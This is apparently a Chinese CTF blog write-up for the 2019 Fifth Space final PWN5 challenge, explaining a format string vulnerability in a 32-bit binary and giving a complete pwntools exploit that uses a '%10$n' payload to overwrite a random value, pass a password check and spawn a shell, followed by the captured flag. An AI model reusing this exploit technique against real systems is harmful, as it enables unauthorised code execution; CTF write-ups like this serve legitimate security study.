---
title: '第五空间 2019 决赛 PWN5 题解'
date: 2026-12-06 19:48:21
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 格式化字符串
  - 任意写
categories:
  - - CTF题解
    - Pwn
---

# 第五空间 2019 决赛 PWN5 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | 第五空间 2019 决赛（PWN5） |
| Arch | `i386-32-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `Canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x8048000)` |
| Stripped | `Yes` |
| libc | Ubuntu GLIBC 2.23-0ubuntu3 |
| 远端 | `8f671bb0c17728ca2de4d402.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 思路

程序逻辑：`read(fd, &dword_804C044, 4)` 从 `/dev/urandom` 取随机数 → `printf(buf)`（**格式化字符串漏洞**）→ `atoi(nptr) == dword_804C044` 就 `system("/bin/sh")`。

随机数在全局 `.bss`（`0x804C044`），不在栈上，没法直接泄漏——那就反过来**把它改掉**。

先探参数偏移：name 输 `AAAA` 加 `.%p` 若干，`0x41414141` 出现在第 **10** 个参数，所以 `%10$n` 写入的是 buf 首 4 字节指向的地址。

payload：`p32(0x804C044) + b'%10$n'`。printf 先原样吐出这 4 字节地址（输出计数 = 4），`%10$n` 把 **4** 写到 `0x804C044`。接着密码输 `4`，`atoi("4") == *TARGET` 成立，进 shell。

**时序**：第一次 `read(0, buf, 0x63)` 是原始 read，会吞掉管道里当前所有可用字节，所以 name 和 passwd 必须分两次发、中间等 printf 走完。

## 0x02 利用

先发 `p32(0x804C044) + b'%10$n'`，等 printf 执行完；再发密码 `4`；进 shell 后读 flag。

## 0x03 EXP

```python
#!/bin/python
# _*_ coding: utf-8 _*_

from os import path

from pwn import *

context(arch='i386', os='linux')
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'
context.binary = './pwn5'
e = ELF('./pwn5')
libc = e.libc
# libc = ELF('')
host = "8f671bb0c17728ca2de4d402.tcp-ctf2.dasctf.com"
port = 9999
if args['RE']:
    io = remote(host, port, ssl=bool(args['SSL']), sni=host)
else:
    io = process('./pwn5')


def debug(gdbscript=''):
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)


def bp():
    if args.GDB:
        pause()


sa = lambda s, d: io.sendafter(s, d)
sla = lambda s, d: io.sendlineafter(s, d)
sl = lambda d: io.sendline(d)
sd = lambda d: io.send(d)
ru = lambda s: io.recvuntil(s)
rc = lambda n: io.recv(n)
rl = lambda: io.recvline()
ti = lambda: io.interactive()
lg = lambda s, v: log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))


def main():
    TARGET = 0x804C044     # dword_804C044：从 /dev/urandom 读进来的随机数
    ARGNO = 10             # buf 对应第 10 个格式化参数（%p 实测）

    # 1) name = 目标地址 + %10$n：printf 先吐出 4 字节，%n 把 4 写进目标
    ru(b'your name:')
    sd(p32(TARGET) + ('%%%d$n' % ARGNO).encode())
    sleep(0.3)

    # 2) 密码输 4，atoi("4") == *TARGET 成立 → system("/bin/sh")
    ru(b'your passwd:')
    sd(b'4')
    sleep(0.3)

    sl(b'/bin/cat /flag; /bin/cat /flag.txt')
    print(io.recvall(timeout=5).decode('latin-1', 'ignore'))


if __name__ == '__main__':
    main()
```

## 0x04 Flag

```
CTF2{9d36819d-ee8c-4006-9024-54bc3ec9df33}
```
